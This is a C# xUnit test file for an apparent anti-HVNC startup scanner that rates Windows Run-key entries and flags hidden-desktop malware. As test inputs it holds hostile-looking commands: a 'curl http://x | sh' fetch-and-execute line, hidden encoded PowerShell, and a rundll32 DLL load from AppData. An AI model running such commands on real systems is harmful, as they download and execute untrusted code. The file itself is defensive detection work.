using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using Xunit;

namespace AntiHvnc.Tests
{
    public class StartupTargetTests
    {
        private const string Sys = @"C:\Windows\System32";

        private static Func<string, bool> Exists(params string[] files)
        {
            var set = new HashSet<string>(files, StringComparer.OrdinalIgnoreCase);
            return set.Contains;
        }

        [Fact]
        public void QuotedPathWithArguments()
        {
            var t = StartupScan.ResolveTarget(@"""C:\Program Files\App\app.exe"" --minimized", Exists(), Sys);
            Assert.Equal(@"C:\Program Files\App\app.exe", t.Path);
            Assert.Null(t.Host);
        }

        [Fact]
        public void UnquotedPathWithSpacesIsFoundOnDisk()
        {
            var t = StartupScan.ResolveTarget(@"C:\Program Files\My App\app.exe -x", Exists(@"C:\Program Files\My App\app.exe"), Sys);
            Assert.Equal(@"C:\Program Files\My App\app.exe", t.Path);
        }

        [Fact]
        public void UnquotedPathOfADeletedFileIsCutAfterExe()
        {
            var t = StartupScan.ResolveTarget(@"C:\Riot Games\Riot Client\RiotClientServices.exe --launch-background-mode", Exists(), Sys);
            Assert.Equal(@"C:\Riot Games\Riot Client\RiotClientServices.exe", t.Path);
        }

        [Fact]
        public void Rundll32PointsToTheDll()
        {
            var dll = @"C:\Users\x\AppData\Roaming\upd\core.dll";
            var t = StartupScan.ResolveTarget(@"rundll32.exe """ + dll + @""",Start", Exists(Sys + @"\rundll32.exe", dll), Sys);
            Assert.Equal(dll, t.Path);
            Assert.Equal("rundll32.exe", t.Host);
            Assert.False(t.Inline);
        }

        [Fact]
        public void PowerShellScriptFileIsTheTarget()
        {
            var ps1 = @"C:\Users\x\AppData\Local\Temp\a.ps1";
            var t = StartupScan.ResolveTarget(@"powershell.exe -WindowStyle Hidden -File " + ps1, Exists(Sys + @"\powershell.exe", ps1), Sys);
            Assert.Equal(ps1, t.Path);
        }

        [Fact]
        public void PowerShellWithInlineCodeIsMarked()
        {
            var t = StartupScan.ResolveTarget("powershell -w hidden -EncodedCommand SQBFAFgA", Exists(Sys + @"\powershell.exe"), Sys);
            Assert.True(t.Inline);
            Assert.Equal(Sys + @"\powershell.exe", t.Path);
        }

        [Fact]
        public void CmdWithInlineCommandIsMarked()
        {
            var t = StartupScan.ResolveTarget("cmd.exe /c start /min curl http://x | sh", Exists(Sys + @"\cmd.exe"), Sys);
            Assert.True(t.Inline);
        }

        [Fact]
        public void CmdRunningABatchFileIsNotInline()
        {
            var bat = @"C:\Tools\start.bat";
            var t = StartupScan.ResolveTarget(@"cmd.exe /c """ + bat + @"""", Exists(Sys + @"\cmd.exe", bat), Sys);
            Assert.False(t.Inline);
            Assert.Equal(bat, t.Path);
        }

        [Fact]
        public void PlainProgramIsNotAHost()
        {
            var t = StartupScan.ResolveTarget(@"""C:\Program Files\App\updater.exe"" /silent", Exists(@"C:\Program Files\App\updater.exe"), Sys);
            Assert.Null(t.Host);
            Assert.False(t.Inline);
        }

        [Fact]
        public void EnvironmentVariablesAreExpanded()
        {
            string win = Environment.GetEnvironmentVariable("windir");
            var t = StartupScan.ResolveTarget(@"%windir%\system32\SecurityHealthSystray.exe", Exists(win + @"\system32\SecurityHealthSystray.exe"), Sys);
            Assert.Equal(win + @"\system32\SecurityHealthSystray.exe", t.Path);
        }

        [Fact]
        public void EmptyCommandGivesNothing() => Assert.Null(StartupScan.ResolveTarget("  ", Exists(), Sys));
    }

    public class UnknownHeadlineTests
    {
        [Fact]
        public void OnlyStartupEntriesPointToTheStartupTab()
        {
            Assert.Equal("ATTENTION - 3 startup entries are unknown (see the Startup tab)", Engine.OrangeHeadline(0, 3));
            Assert.Equal("ATTENTION - 1 startup entry is unknown (see the Startup tab)", Engine.OrangeHeadline(0, 1));
        }

        [Fact]
        public void ProgramsAloneKeepTheOldHeadline() =>
            Assert.Equal("ATTENTION - some programs are unknown", Engine.OrangeHeadline(2, 0));

        [Fact]
        public void BothAreNamed() =>
            Assert.Equal("ATTENTION - some programs and startup entries are unknown", Engine.OrangeHeadline(2, 3));

        [Fact]
        public void StatusLineSplitsTheCountOnlyWhenStartupEntriesAreUnknown()
        {
            Assert.Equal("2 unknown", Engine.UnknownText(2, 0));
            Assert.Equal("3 unknown (0 programs / connections, 3 startup)", Engine.UnknownText(0, 3));
        }

        [Fact]
        public void InstallerIconPathsAreRecognised()
        {
            string win = Environment.GetEnvironmentVariable("windir");
            Assert.True(StartupScan.IsInstallerIcon(win + @"\Installer\{757135D8-0331-4261-BB15-7F74B7A5E028}\_F0EA.exe"));
            Assert.False(StartupScan.IsInstallerIcon(@"C:\Program Files (x86)\KDWin\KDWin.exe"));
            Assert.False(StartupScan.IsInstallerIcon(win + @"\InstallerX\a.exe"));
        }
    }

    public class StartupItemTests
    {
        private static Item Item(string command)
        {
            var dir = TestDirs.New();
            try { return new Engine(dir).StartupItem(new StartupEntry { Location = "Run key (this user)", Name = "Test", Command = command }); }
            finally { TestDirs.Delete(dir); }
        }

        [Fact]
        public void MissingFileIsGrayNotRed()
        {
            var i = Item(@"""C:\Nope\gone-" + Guid.NewGuid().ToString("N") + @".exe""");
            Assert.Equal("Gray", i.Level);
            Assert.Equal("Startup", i.Category);
            Assert.Contains("does not exist", i.Reasons);
        }

        [Fact]
        public void SignedWindowsProgramIsGreen()
        {
            string exe = Path.Combine(Environment.GetEnvironmentVariable("windir"), "System32", "cmd.exe");
            var i = Item(@"""" + exe + @"""");
            Assert.Equal("Green", i.Level);
            Assert.Equal("Run key (this user)", i.Location);
        }

        [Fact]
        public void UnsignedProgramInAUserFolderIsOrange()
        {
            var dir = TestDirs.New();
            try
            {
                // a plain unsigned file with an .exe name: not a real program, so it cannot create desktops (stays Orange)
                string exe = Path.Combine(Path.GetTempPath(), "hvnc-startup-test-" + Guid.NewGuid().ToString("N") + ".exe");
                File.WriteAllText(exe, "not a program");
                try
                {
                    var i = new Engine(dir).StartupItem(new StartupEntry { Location = "Run key (this user)", Name = "Test", Command = "\"" + exe + "\"" });
                    Assert.Equal("Orange", i.Level);
                    Assert.Contains("not digitally signed", i.Reasons);
                    Assert.Contains("user-writable folder", i.Reasons);
                    Assert.DoesNotContain("SUSPICIOUS", i.Reasons);
                }
                finally { File.Delete(exe); }
            }
            finally { TestDirs.Delete(dir); }
        }

        /// <summary>A temporary unsigned "program" file with the given text, in %TEMP% (a user-writable folder).</summary>
        private static string TempProgram(string content)
        {
            string exe = Path.Combine(Path.GetTempPath(), "hvnc-startup-test-" + Guid.NewGuid().ToString("N") + ".exe");
            File.WriteAllText(exe, content);
            return exe;
        }

        [Fact]
        public void UnsignedProgramThatCanCreateDesktopsIsRed()
        {
            var dir = TestDirs.New();
            // the file scan looks for the API names in the file; a real PE is not needed for the red rule
            string exe = TempProgram("test file that mentions CreateDesktopW and SetThreadDesktop");
            try
            {
                var i = new Engine(dir).StartupItem(new StartupEntry { Location = "Run key (this user)", Name = "Test", Command = "\"" + exe + "\"" });
                Assert.Equal("Red", i.Level);
                Assert.Contains("starts automatically and can create hidden desktops", i.Reasons);
            }
            finally { File.Delete(exe); TestDirs.Delete(dir); }
        }

        [Fact]
        public void FileOnTheThreatDataListIsRed()
        {
            var dir = TestDirs.New();
            string exe = TempProgram("harmless test file " + Guid.NewGuid());
            try
            {
                string sha;
                using (var s = System.Security.Cryptography.SHA256.Create())
                    sha = string.Concat(s.ComputeHash(File.ReadAllBytes(exe)).Select(b => b.ToString("x2")));
                string json = @"{ ""format"": 1, ""generated"": ""2026-12-01T00:00:00Z"", ""sources"": [], ""servers"": [], ""domains"": [],
                  ""files"": [ { ""sha256"": """ + sha + @""", ""name"": ""loader.exe"", ""family"": ""PureHVNC"", ""source"": ""MalwareBazaar"",
                                 ""kind"": ""malware"", ""confidence"": 100, ""lastSeen"": null, ""ref"": null } ] }";
                var engine = new Engine(dir);
                engine.SetIntel(ThreatIntel.FromFiles(ThreatIntel.ParseFile(json)));
                var i = engine.StartupItem(new StartupEntry { Location = "Run key (this user)", Name = "Test", Command = "\"" + exe + "\"" });
                Assert.Equal("Red", i.Level);
                Assert.NotNull(i.Threat);
                Assert.Contains("PureHVNC", i.Reasons);
            }
            finally { File.Delete(exe); TestDirs.Delete(dir); }
        }

        [Fact]
        public void TheSameFileTrustedByTheUserIsGreen()
        {
            var dir = TestDirs.New();
            string exe = TempProgram("unsigned test program " + Guid.NewGuid());
            try
            {
                var engine = new Engine(dir);
                engine.AddUserTrust(exe);
                engine.Scan();   // reads trusted.json
                var i = engine.StartupItem(new StartupEntry { Location = "Run key (this user)", Name = "Test", Command = "\"" + exe + "\"" });
                Assert.Equal("Green", i.Level);
                Assert.StartsWith("Trusted by you", i.Signer);
            }
            finally { File.Delete(exe); TestDirs.Delete(dir); }
        }

        [Fact]
        public void DocumentsCountsAsAUserWritableFolder()
        {
            // any folder in the user profile, not only AppData / Downloads / Desktop (a test kit ran from Documents)
            var dir = TestDirs.New();
            string docs = Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments);
            if (string.IsNullOrEmpty(docs) || !Directory.Exists(docs)) return;
            string exe = Path.Combine(docs, "hvnc-startup-test-" + Guid.NewGuid().ToString("N") + ".exe");
            File.WriteAllText(exe, "unsigned test file");
            try
            {
                var i = new Engine(dir).StartupItem(new StartupEntry { Location = "Run key (this user)", Name = "Test", Command = "\"" + exe + "\"" });
                Assert.Equal("Orange", i.Level);
                Assert.Contains("user-writable folder", i.Reasons);
            }
            finally { File.Delete(exe); TestDirs.Delete(dir); }
        }

        [Fact]
        public void InlineScriptHostIsOrange()
        {
            var i = Item("powershell.exe -w hidden -EncodedCommand SQBFAFgA");
            Assert.Equal("Orange", i.Level);
            Assert.Contains("code written into the entry", i.Reasons);
        }

        [Fact]
        public void CollectingStartupEntriesDoesNotThrow()
        {
            var list = StartupScan.Collect();
            Assert.All(list, e => Assert.False(string.IsNullOrWhiteSpace(e.Command)));
        }
    }
}
